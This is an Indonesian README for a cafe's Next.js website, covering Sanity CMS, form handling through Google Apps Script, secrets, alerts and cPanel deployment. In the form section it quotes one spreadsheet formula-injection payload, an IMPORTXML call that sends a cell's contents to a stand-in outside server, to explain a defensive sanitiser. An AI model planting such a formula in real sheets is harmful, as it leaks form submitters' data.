# Kalih Signature

Website Kalih Signature: cafe, working space, dan meeting room di Tegal.
Next.js 16 (App Router) + Tailwind CSS 4, artikel dikelola lewat Sanity CMS,
dan form-form disimpan ke Google Sheet lewat Google Apps Script.

Dihosting di DomaiNesia sebagai aplikasi Node.js di cPanel (Passenger di
belakang Apache/LiteSpeed), bukan Vercel dan bukan VPS dengan akses root.
Konsekuensinya ada di bagian [Deploy](#deploy): aplikasinya jalan sebagai satu
proses persisten, dan sebagian header respons diatur oleh web server yang tidak
bisa disentuh dari repo ini. Deploy otomatis setiap push ke `main`.

## Menjalankan secara lokal

```bash
pnpm install
cp .env.example .env.local   # lalu isi nilainya, lihat bagian Environment
pnpm dev                     # http://localhost:3000
```

Perintah lain:

| Perintah         | Kegunaan                                             |
| ---------------- | ---------------------------------------------------- |
| `pnpm lint`      | ESLint (config `eslint-config-next`)                  |
| `pnpm typecheck` | `tsc --noEmit`                                        |
| `pnpm test`      | Unit test `lib/**/*.test.ts` (test runner bawaan Node) |
| `pnpm build`     | Build produksi (`output: "standalone"`)               |

Ketiga yang pertama juga dijalankan otomatis di setiap pull request lewat
`.github/workflows/ci.yml`.

## Struktur

```
app/(site)/           Halaman situs publik: yang kebagian navbar dan footer
app/studio/           Sanity Studio, sengaja di luar (site) supaya polos
app/api/              Route handler form
app/layout.tsx        Kerangka <html>/<body> saja, dipakai bersama keduanya
components/           Komponen halaman; components/ui berisi bagian yang dipakai ulang
lib/constants.ts      Nomor WhatsApp, alamat, jam buka, tautan sosial media
lib/forms/            Validasi, rate limit, honeypot, dan pengiriman ke Apps Script
lib/sanity/           Client, query GROQ, dan helper gambar Sanity
lib/musim.ts          Tanggal tampilan Ramadhan dan Lebaran
sanity/schemaTypes/   Skema dokumen Sanity (artikel, flyer promo)
scripts/apps-script/  Isi Google Apps Script per form — bukan kode yang ikut di-build
```

## Artikel (Sanity)

Editor membuka **/studio** di situs ini (Sanity Studio yang di-embed; akses
diatur dari dashboard Sanity, bukan dari kode). Halaman artikel memakai ISR
dengan `revalidate = 60`, jadi tulisan yang baru dipublish muncul di situs
paling lama satu menit kemudian tanpa perlu deploy ulang.

Tanggal yang tampil di kartu dan halaman artikel diambil dari field opsional
**Tanggal Terbit** (`publishedAt`); dibiarkan kosong — dan itu yang normal —
yang dipakai adalah tanggal dokumennya dibuat. Isi hanya kalau artikelnya perlu
bertanggal lain, misalnya tulisan lama yang baru dipindahkan ke Studio. Urutan
daftar artikel mengikuti tanggal yang sama.

Query-nya ada dua bentuk di `lib/sanity/queries.ts` dan pemilihannya penting:
`ARTICLE_CARD_PROJECTION` untuk semua daftar (grid, "Artikel Lainnya", blok
artikel di homepage) dan `ARTICLE_PROJECTION` yang ikut membawa badan tulisan,
hanya untuk halaman artikel. Satu halaman grid berisi 8 kartu: dengan badan
tulisan ikut terbawa, responsnya sekitar 59 KB, tanpa itu 4,7 KB. Halaman
`/artikel` dinamis karena membaca `searchParams`, jadi selisih itu terulang di
setiap kunjungan.

Artikel yang tampil besar di blok "Featured Story" adalah yang ditandai
`featured` di Studio, atau artikel terbaru kalau belum ada satu pun yang
ditandai. Grid di bawahnya mengecualikan artikel itu berdasarkan `_id` yang
benar-benar ditampilkan (`FEATURED_ID`), bukan berdasarkan tanda `featured`.
Menyaring berdasarkan tandanya meleset di dua arah: tanpa artikel bertanda,
artikel terbaru muncul dua kali (di blok atas dan sebagai kartu pertama), dan
dengan dua artikel bertanda, yang kedua hilang sama sekali dari daftar.

### Backup

`.github/workflows/sanity-backup.yml` menyalin semua dokumen yang sudah dipublish (artikel
dan metadata gambar) ke `production.ndjson` setiap hari jam 03.30 WIB, disimpan 90 hari.
Berkas gambarnya ikut setiap tanggal 1 dan disimpan 35 hari. Draft di Studio tidak ikut.
Tanpa token, karena dataset-nya publik. Kalau gagal, grup Telegram dikabari.

Memulihkan artikel yang terhapus atau tertimpa:

1. Actions > Sanity backup > run terakhir sebelum kejadian > unduh `sanity-dokumen-*`.
2. Dari root repo ini: `pnpm exec sanity login`, lalu
   `pnpm exec sanity datasets import production.ndjson --project-id h8fke5co --dataset production --replace`.
   `--replace` menimpa dokumen dengan `_id` yang sama dan membiarkan yang lain; pakai
   `--missing` untuk cuma mengembalikan yang hilang tanpa menimpa apa pun.

   Diuji 15 Oktober 2026 dengan backup kalih-signature: diimpor ke dataset kosong, lalu
   104 dokumen dibandingkan satu per satu dengan `production`. Tidak ada yang hilang atau
   berbeda isinya, dan gambarnya tetap terbuka. Untuk mencoba ke dataset selain
   `production` (disarankan sebelum menimpa yang asli), tambahkan
   `--allow-assets-in-different-dataset`, karena dokumen gambarnya tercatat milik
   `production`. Dataset uji dibuat dengan `sanity datasets create <nama>` dan dihapus
   lagi dengan `sanity datasets delete <nama> --force`.

Gambar cuma perlu dipulihkan kalau project Sanity-nya sendiri hilang. Berkas di
`sanity-gambar-*` dinamai sama dengan URL CDN di field `url` dokumen
`sanity.imageAsset`, jadi tiap gambar bisa dicocokkan lagi ke artikelnya.

Backup manual dari laptop: `node scripts/backup-sanity.mjs [folder] [--gambar]`.

## Flyer promo, Ramadhan, dan Lebaran

**Flyer promo** di `/hubungi` diisi lewat Studio (dokumen "Flyer Promo"). Tampil dan hilang
sendiri menurut Mulai Tampil dan Hari Terakhir (WIB), paling banyak enam sekaligus. Supaya
flyer yang baru dipublish langsung muncul, filter webhook Sanity harus
`_type in ["article", "promo"]`. Tanpa itu flyer tetap muncul, tapi menunggu revalidate
halaman.

**Lebaran**: hero beranda dan kepala `/hubungi` berganti jadi meja penuh hidangan Kalih selama
rentang tanggal di `lib/musim.ts`, tanpa deploy. Tambahkan satu baris di sana setiap tahun
setelah SKB libur nasional terbit. Env `TEMA_LEBARAN` bisa memaksanya `nyala` atau `mati`.
Meja dan piringnya dipotong dari foto dan poster menu Kalih oleh `scripts/lebaran-meja.py`,
susunannya ada di `components/lebaran/`. Kalau menunya berganti, sesuaikan juga piringnya.

**Ramadhan**: halaman `/ramadhan` sudah bisa dibuka lewat alamatnya, tapi belum ditautkan,
tidak masuk sitemap, dan `noindex` selama `RAMADHAN_TAYANG` di `lib/ramadhan.ts` masih
`false`. Sebelum diubah ke `true`, isi dulu menu serta isi dan harga paketnya dari klien.
Foto magribnya diolah dari foto sore oleh `scripts/ramadhan-magrib.py`, dan foto hidangannya
dipotong dari poster menu oleh `scripts/ramadhan-menu.py`.

**Pesan antar** di `/hubungi`: `PESAN_LANGSUNG_TAYANG` di `lib/pesan-antar.ts` menyembunyikan
jalur pesan langsung dan menyisakan GoFood. Saran nama menunya juga di berkas itu; sesuaikan
setiap kali poster menu diganti (`pnpm test` gagal kalau ada nama yang sudah tidak tercantum).

## Form

Delapan form di situs ini semuanya mengirim ke route handler di `app/api`, lalu
route handler itu yang meneruskan ke Google Apps Script dari sisi server.
Browser tidak pernah memanggil URL Apps Script langsung — dengan begitu URL-nya
tidak ikut ter-bundle ke JavaScript client dan status pengirimannya benar-benar
bisa diperiksa (dari browser, `mode: "no-cors"` selalu terlihat berhasil).

| Form                                       | Route handler        | Apps Script                |
| ------------------------------------------ | -------------------- | -------------------------- |
| Kolaborasi KOL (`/hubungi/kolaborasi`)      | `/api/kolaborasi`    | `collaboration-form.gs`    |
| Kolaborasi komunitas (`/hubungi/komunitas`) | `/api/komunitas`     | `community-form.gs`        |
| Vendor partner (`/vendor`)                  | `/api/vendor`        | `vendor-form.gs`           |
| Kontak, event, pesan antar, kolaborasi homepage, newsletter | `/api/pesan`      | `pesan-form.gs` (satu Sheet, tab per form) |

Tiap route menegakkan ulang aturan isian di server (`lib/forms/validate.ts`),
menyaring bot lewat honeypot, membatasi lima pengiriman per 10 menit per IP, dan
menolak submit yang dipicu dari situs lain. Pemeriksaan terakhir itu ada karena
POST berisi `FormData` termasuk "simple request": browser mengirimkannya
lintas-origin tanpa preflight, jadi halaman mana pun bisa memasang form
tersembunyi yang mem-POST ke endpoint ini memakai browser pengunjung. Yang
dibandingkan adalah host pada header `Origin` dengan host situs ini sendiri
(lewat `X-Forwarded-Host`), bukan dengan `NEXT_PUBLIC_SITE_URL`, supaya ikut
benar di localhost dan kalau domainnya berganti.
Reservasi di `/ramadhan` menumpang jenis form event, jadi masuk tab Event.
Form kontak, inquiry event, pesan antar, dan kolaborasi di homepage tetap membuka WhatsApp
setelah dikirim — isiannya disimpan lebih dulu supaya calon tamu tidak hilang
kalau chat WhatsApp-nya batal dikirim atau popup-nya diblokir browser.

Setelah tersimpan, pengunjung dipindahkan ke `/terima-kasih/<form>` (isinya di
`lib/forms/thank-you.ts`, slug-nya sama dengan `form_type` di GTM). Satu
pengecualian: keempat form WhatsApp tetap di tempat kalau penyimpanannya
gagal atau popup-nya diblokir, karena tombol "Buka WhatsApp" di sana satu-satunya
jalan pesannya sampai.

Halaman itu hanya bisa dibuka setelah mengisi form. Route handler memasang cookie
`form-submitted` (10 menit, Path khusus halaman terima kasih form itu) hanya untuk
kiriman yang benar-benar tersimpan, bukan untuk yang terjaring honeypot. Yang
membuka URL-nya tanpa cookie dilempar balik ke form-nya.

Langkah deploy tiap Apps Script ada di komentar paling atas file `.gs`
masing-masing. Yang penting: **shared secret tidak boleh ditulis di file `.gs`**
(file itu ikut ter-commit) — simpan di *Project Settings > Script properties*
dengan nama `SHARED_SECRET`, dan pasang nilai yang sama sebagai
`FORMS_SHARED_SECRET` di environment aplikasi.

Keduanya wajib terisi. Apps Script menolak permintaan yang tokennya tidak cocok,
termasuk permintaan tanpa token sama sekali, jadi salah satu sisi yang kosong
membuat form berhenti menyimpan dan tercatat sebagai `unauthorized` di log
aplikasi. Sikap itu sengaja dibalik dari sebelumnya: dulu sisi yang kosong cuma
mematikan pemeriksaannya, dan karena deployment `.gs` memakai *Who has access:
Anyone*, selama itu siapa pun yang tahu URL `/exec` bisa menulis ke Sheet tanpa
ada satu pun tanda bahwa penjaganya tidak bekerja.

Akibatnya, secret yang cuma diperbarui di sebagian tempat membuat form yang
tertinggal gagal diam-diam sampai ada pengunjung yang mengirim. Ini sudah pernah
terjadi (18 September 2026): project vendor belum pernah diberi `SHARED_SECRET`,
dan project Legal Clinic masih memegang nilai lama. Keduanya baru ketahuan dari
peringatan bot Telegram setelah ada kiriman yang gagal.

**Checklist tiap kali `FORMS_SHARED_SECRET` diganti, atau tiap kali membuat
project Apps Script baru:**

1. Perbarui nilainya di env Setup Node.js App cPanel (lalu Restart) dan di
   `.env.local` lokal.
2. Samakan Script Property `SHARED_SECRET` di **keempat** project, satu per satu:
   - [ ] Sheet kolaborasi KOL (`collaboration-form.gs`)
   - [ ] Sheet komunitas (`community-form.gs`)
   - [ ] Sheet vendor partner (`vendor-form.gs`)
   - [ ] Sheet pesan (`pesan-form.gs`: kontak, event, pesan antar, kolaborasi
     homepage, newsletter)
3. Kirim satu kiriman uji ke tiap form di tabel atas, lalu hapus barisnya dari
   Sheet. Script Property dibaca tiap permintaan, jadi tidak perlu deploy ulang
   Apps Script.

Kiriman uji yang sama juga layak dilakukan sebelum sebuah form mulai diiklankan.

> **Berkas `.gs` tidak ikut ter-deploy oleh GitHub Actions.** Isinya harus
> ditempel ulang sendiri ke editor Apps Script tiap kali berubah, lalu
> *Deploy > Manage deployments > ikon pensil > Version: New version > Deploy*
> supaya URL `/exec`-nya tidak berubah. Selama itu belum dilakukan, perubahan
> pada file-file di `scripts/apps-script/` tidak berlaku apa-apa.

Tiap nilai yang ditulis ke Sheet dibungkus `safeCell()`: Google Sheets
mengeksekusi sel yang diawali `=`, `+`, `-`, atau `@` sebagai formula, dan
isian form hanya dibatasi panjangnya — tanpa itu isian seperti
`=IMPORTXML("https://server-asing/?bocor="&A2, "//a")` tersimpan sebagai formula
hidup dan berjalan begitu Sheet-nya dibuka.

Tiga hal lain di jalur yang sama, ditambahkan dari audit September 2026:

- **Kiriman ulang tidak ditulis dua kali.** Tiap submit membawa `submissionId`
  (`lib/forms/submission-id.ts`). Route handler menunggu Apps Script paling lama
  25 detik, tapi Apps Script yang ditinggal tetap selesai menulis; pengunjung
  yang lalu mengirim ulang membawa penanda yang sama, dan `saveOnce()` di `.gs`
  mengenalinya lewat `CacheService` dan `LockService`.
- **Email notifikasi yang gagal tercatat di log aplikasi.** `sendNotification()`
  mengembalikan `mail: "failed"` ke route handler, yang mencatat
  `email notifikasinya GAGAL terkirim`. Datanya tetap tersimpan dan pengunjung
  tetap dijawab berhasil. Kalau baris itu muncul, kuota MailApp hampir pasti
  habis dan lead hari itu hanya ada di Sheet.
- **Nomor telepon di form kontak dan event dinormalkan ke `+62...`** sebelum
  diteruskan, karena Sheets membuang nol di depan angka. Baris lama di tab
  Kontak dan Event yang nomornya tanpa nol perlu dibetulkan manual.

Dua perubahan pertama baru berlaku setelah keempat berkas `.gs` ditempel ulang dan
di-deploy sebagai *New version*. Sebelum itu route handler tetap bekerja seperti
biasa: script lama mengabaikan `submissionId` dan tidak mengirim `mail`.

Setiap submit yang tersimpan juga mendorong event `lead_submit_success` ke
`dataLayer` dengan `form_type` (daftarnya di `lib/analytics.ts`, tanpa isian
pengunjung). Event ini yang harus dipakai sebagai trigger tag konversi di GTM,
bukan trigger Form Submission atau klik tautan.

Tambahan dari audit 17 September 2026:

- **Event konversi membawa `event_id`**, yaitu `submissionId` kiriman yang sama.
  Supaya Meta tidak menghitung Lead dua kali (Pixel dan Conversions API), buat
  Data Layer Variable `event_id` di GTM lalu isikan ke kolom Event ID pada tag
  Pixel maupun CAPI. Tanpa langkah GTM itu, nilainya ada tapi tidak dipakai.
- **Asal kunjungan ikut tersimpan.** `utm_*`, `gclid`, dan `fbclid` dari URL
  pendaratan disimpan di browser selama 90 hari (`lib/forms/attribution.ts`) lalu
  dikirim bersama tiap form. Di Sheet muncul sebagai kolom "UTM Source", "GCLID",
  dan seterusnya, ditambahkan otomatis di ujung kanan saat pertama kali ada
  nilainya. Kolom yang ditambahkan tim sendiri tidak tertimpa. Baru berlaku
  setelah keempat berkas `.gs` ditempel ulang dan di-deploy sebagai *New version*;
  sebelum itu parameternya diabaikan tanpa error.
- **Kegagalan form bisa dikirim ke grup tim.** Isi `OPS_ALERT_WEBHOOK_URL`
  (Telegram, Slack, atau Discord, lihat `.env.example`) di env cPanel.
  Pemberitahuan dikirim saat form gagal menyimpan ke Sheet atau email
  notifikasinya gagal, paling sering sekali per jam per jenis masalah per form.
  Kosong berarti yang tersisa cuma log Passenger seperti sebelumnya.

### Grup tim (bot Telegram)

Satu webhook `OPS_ALERT_WEBHOOK_URL` dipakai semua kabar operasional berikut.
Isinya tidak pernah memuat nama, nomor, email, atau isi pesan pengunjung: yang
butuh detail membuka Sheet.

| Pesan | Asal | Syarat aktif |
| ----- | ---- | ------------ |
| Lead baru (jenis form + sumber kampanye), paling banyak 30 per jam | `lib/ops-alert.ts` | env cPanel + Restart |
| Form gagal menyimpan / email notifikasi gagal, sekali per jam per masalah | `lib/forms/handler.ts` | env cPanel + Restart |
| Header IP proxy hilang atau lonjakan submit | `lib/forms/rate-limit.ts` | env cPanel + Restart |
| Deploy berhasil, gagal, atau dibatalkan | `.github/workflows/deploy.yml` | secret GitHub `OPS_ALERT_WEBHOOK_URL` |
| Situs tidak membalas HTTP 200 (dicek tiap 15 menit), link atau gambar rusak (Senin), domain hampir habis (Senin) | `Marlblue/website-ops`, `.github/workflows/` | secret `OPS_ALERT_WEBHOOK_URL` di repo website-ops |
| Rekap jumlah lead kemarin, jam 08.00 WIB | `scripts/apps-script/*.gs` | lihat di bawah |

`next dev` sengaja tidak mengirim apa pun, walaupun `.env.local` di laptop berisi
webhook yang sama.

Rekap harian berjalan di tiap project Apps Script (empat pesan per pagi, satu per
Sheet), jadi perlu dipasang manual di keempatnya:

1. Tempel ulang isi `.gs` terbaru, lalu *Deploy > Manage deployments > New version*.
2. *Project Settings > Script properties*: tambah `OPS_ALERT_WEBHOOK_URL` dengan
   nilai yang sama seperti di env cPanel.
3. Di editor, pilih fungsi `pasangRekapHarian` lalu Run, dan setujui izin baru
   yang diminta (memanggil URL luar dan mengatur trigger). Aman dijalankan ulang.
4. Untuk mencoba tanpa menunggu besok pagi, jalankan `kirimRekapHarian`.

Ketiga pemeriksaan itu dulu jalan di repo ini (`uptime.yml`, `cek-link.yml`,
`domain.yml`) dan dipindah ke website-ops pada 30 November 2026, waktu repo ini masih
private: setiap run memakan jatah menit Actions akun, dibulatkan ke 1 menit walau cuma
jalan 10 detik, dan jatah gratis 2.000 menit habis bulan itu sampai deploy ikut berhenti.
Sekarang repo ini publik juga, tapi pemeriksaan semua situs klien tetap dikumpulkan di
website-ops supaya klien baru cukup ditambah satu job di sana.

## Repo publik

Repo ini dibuat ulang sebagai repo publik pada 30 November 2026, dengan riwayat baru
mulai dari satu commit. Riwayat lamanya (sampai PR #88) sempat disimpan di repo private
`Marlblue/kalih-signature-arsip`, yang dihapus pada 7 Desember 2026, jadi riwayat itu sudah
tidak ada di mana pun. Riwayat lama tidak dibawa karena
memuat nama dan foto narasumber Legal Clinic yang dicabut atas permintaan yang
bersangkutan (lihat CLAUDE.md), dan repo publik membuat setiap commit lama terbaca.

Akibatnya untuk siapa pun yang bekerja di sini:

- Semua yang di-commit terbaca publik selamanya, termasuk setelah dihapus. Nama orang
  yang minta tidak ditampilkan, alamat email, isi form pengunjung, dan nilai rahasia tidak
  boleh masuk ke berkas mana pun, termasuk tes dan komentar.
- Log Actions dan artifact (laporan Lighthouse, jejak tes, backup Sanity) bisa dibuka
  siapa pun. Backup Sanity aman karena dataset-nya memang publik dan diambil tanpa token,
  jadi draft tidak ikut. Jangan tambahkan artifact yang memuat data pengunjung.
- Secret GitHub tetap rahasia dan tidak ikut terbuka. Pull request dari fork tidak
  mendapat secret.

Kolom **"Rencana Kegiatan"** di Sheet komunitas dulu selalu kosong karena field
`activity` tidak ada di form maupun di `app/api/komunitas/route.ts`. Sekarang
field-nya sudah ada di keduanya, jadi kolom itu terisi sendiri. `community-form.gs`
tidak ikut berubah: script itu memang sudah membaca `params.activity` sejak awal,
jadi tidak perlu ditempel ulang ke editor Apps Script.

## Environment

Daftar lengkapnya beserta penjelasan ada di [`.env.example`](.env.example).
Ringkasnya:

- `NEXT_PUBLIC_SITE_URL`, `NEXT_PUBLIC_GTM_ID` — URL kanonik dan Google Tag Manager.
- `NEXT_PUBLIC_SANITY_*` — project ID, dataset, dan versi API Sanity.
- `COLLAB_SCRIPT_URL`, `COMMUNITY_SCRIPT_URL`, `VENDOR_SCRIPT_URL`,
  `PESAN_SCRIPT_URL` — URL `/exec` tiap Apps Script.
- `FORMS_SHARED_SECRET` — bukti bahwa request datang dari situs ini.

Di produksi, env dirawat di dua tempat, sama seperti nawwaf_friends dan sdbi:

| Env | Tempat | Kapan dibaca |
| --- | ------ | ------------ |
| `NEXT_PUBLIC_*` | GitHub > Settings > Secrets and variables > Actions > **Variables** | Saat build di runner |
| URL Apps Script, `FORMS_SHARED_SECRET`, `OPS_ALERT_WEBHOOK_URL`, `SANITY_REVALIDATE_SECRET`, `TEMA_LEBARAN` | cPanel > Setup Node.js App > Environment variables | Saat app start (klik Restart setelah mengubah) |

`OPS_ALERT_WEBHOOK_URL` juga disalin ke secret GitHub dengan nama yang sama,
karena kabar deploy dan cek situs berjalan di GitHub Actions yang tidak bisa
membaca env cPanel. Tidak ada `.env.local` yang ikut ter-deploy.

## Deploy

Push ke `main` menjalankan `.github/workflows/deploy.yml`: build di runner,
kirim hasil `standalone` lewat SSH ke DomaiNesia, lalu restart aplikasi dengan
`touch tmp/restart.txt` (Passenger). Secret yang dibutuhkan:
`SSH_HOST`, `SSH_PORT`, `SSH_USERNAME`, `SSH_PRIVATE_KEY`, dan
`SSH_PASSPHRASE` (boleh kosong kalau key-nya tanpa passphrase). Opsional:
`OPS_ALERT_WEBHOOK_URL` (kabar deploy) dan `HEALTHCHECK_URL` kalau alamat yang dicek setelah restart bukan
`https://kalihcoffee.com/`.

Build baru dibongkar ke `.next/standalone.incoming` dulu, baru ditukar dengan
dua `mv`, jadi tidak ada momen di mana aplikasi menunjuk ke direktori yang
isinya setengah jadi. Versi sebelumnya disimpan sebagai
`.next/standalone.previous` sampai deploy berikutnya.

Setelah restart, workflow menunggu situsnya membalas HTTP 200 (12 percobaan,
jeda 10 detik) dan memastikan aset build ini yang dilayani. Kalau gagal, langkah
"Kembalikan versi sebelumnya" menukar `.previous` balik dan me-restart app; build
yang gagal disimpan sebagai `.next/standalone.gagal` untuk diperiksa. Deploy-nya
tetap ditandai merah. Rollback manual (misalnya bug yang baru ketahuan setelah
deploy hijau):

```bash
cd ~/kalihcoffee
rm -rf .next/standalone.gagal
mv .next/standalone .next/standalone.gagal
mv .next/standalone.previous .next/standalone
touch tmp/restart.txt
```

Host key server baru diperiksa kalau secret `SSH_FINGERPRINT` diisi (sidik jari
SHA256 host key, lihat cPanel > SSH Access atau `ssh-keyscan -p <port> <host> |
ssh-keygen -lf -`). Kosong = host key apa pun diterima, jadi sebaiknya diisi.

### Header yang diubah oleh server, bukan oleh aplikasi

Tiga hal berikut tidak bisa diperbaiki dari repo ini: semuanya terjadi di
lapisan web server DomaiNesia (Apache/LiteSpeed di depan Passenger). Dua yang
pertama terlihat di audit Lighthouse produksi, yang ketiga baru kelihatan
sesudah deploy.

1. **`/_next/image` keluar tanpa `Cache-Control` sama sekali.** Next sendiri
   sudah mengirim `public, max-age=31536000, must-revalidate` untuk respons itu
   (bisa dicek dengan `next start` di lokal), tapi di produksi header-nya
   hilang. Akibatnya semua gambar hasil optimasi diunduh ulang tiap kunjungan —
   sekitar 687 KiB per pengunjung yang kembali. Perbaikannya: jangan strip
   header dari aplikasi untuk path `/_next/` di konfigurasi server/`.htaccess`.
   Menambah aturan `headers()` di `next.config.ts` **tidak** membantu: handler
   gambar Next memasang header-nya sendiri dan aturan itu tidak menjangkaunya.

2. **Berkas di `/public` menerima dua `Cache-Control`.** Server menambahkan
   `max-age=2592000` miliknya sendiri di depan `public, max-age=31536000,
   immutable` dari `next.config.ts`; browser menggabungkan keduanya dan
   `max-age` yang pertama yang dipakai, jadi kebijakan aplikasinya tidak
   pernah berlaku. Matikan `mod_expires`/aturan cache bawaan untuk path yang
   sudah ditangani aplikasi.

3. **Halaman HTML tetap disajikan basi setelah deploy.** Ini yang paling
   membingungkan: deploy sukses, aplikasinya sudah versi baru, tapi pengunjung
   masih melihat halaman lama. Responsnya membawa `X-Cache-Status: HIT` dan
   `X-Cache-Zone: dynamic`, jadi yang menjawab adalah cache proxy DomaiNesia,
   bukan aplikasinya. Cara memastikan bahwa yang basi memang cuma cache-nya:

   ```bash
   # lewat cache: isinya versi lama
   curl -sS -D - https://kalihcoffee.com/hubungi | grep -i x-cache-status
   # menembak origin: isinya versi baru
   curl -sS -D - "https://kalihcoffee.com/hubungi?cb=$RANDOM" | grep -i x-cache-status
   ```

   Kalau yang kedua sudah menampilkan perubahan terbaru sementara yang pertama
   belum, deploy-nya tidak gagal. Perbaikannya di sisi server: jangan cache
   respons HTML dari aplikasi, atau setidaknya hormati `Cache-Control` yang
   sudah dikirim Next. Perhatikan juga bahwa langkah `Verify site responds` di
   `deploy.yml` cuma memastikan HTTP 200, jadi langkah itu tetap hijau selama
   cache lama masih dijawab.

Karena aplikasinya berjalan sebagai satu proses Node yang persisten, rate limit
form disimpan di memori proses — hitungannya ikut ter-reset tiap deploy. Kalau
nanti pindah ke banyak instance atau ke serverless, bagian itu perlu diganti
penyimpanan bersama.

### Hal yang mudah terlewat

- **Build dikerjakan di runner CI, bukan di laptop.** Server berjalan di Linux,
  jadi paket yang membawa binary native (terutama `sharp`) harus dirakit di
  sana. Paket `standalone` yang dikirim sudah memuat binary yang benar.
- **`sharp` ada di `dependencies`, bukan `devDependencies`.** Optimizer gambar
  Next memakainya saat runtime, jadi memindahkannya kembali akan mematikan
  `/_next/image` di produksi tanpa error yang jelas. Build script-nya memang
  dilewati (`ignoredBuiltDependencies` di `pnpm-workspace.yaml`), tapi itu tidak
  masalah: sharp memakai binary prebuilt.
- **`NEXT_PUBLIC_*` dibekukan saat build.** Mengubahnya di panel cPanel tidak
  berpengaruh apa pun; nilainya harus sudah benar di repository Variables GitHub
  sebelum build berjalan.
- **Studio `/studio` menyumbang chunk sekitar 4,3 MB**, tapi chunk itu hanya
  dimuat di rute tersebut dan tidak menyentuh halaman pengunjung. Kerentanan
  dependensi yang muncul di `pnpm audit` sebagian besar juga berasal dari pohon
  Studio ini.
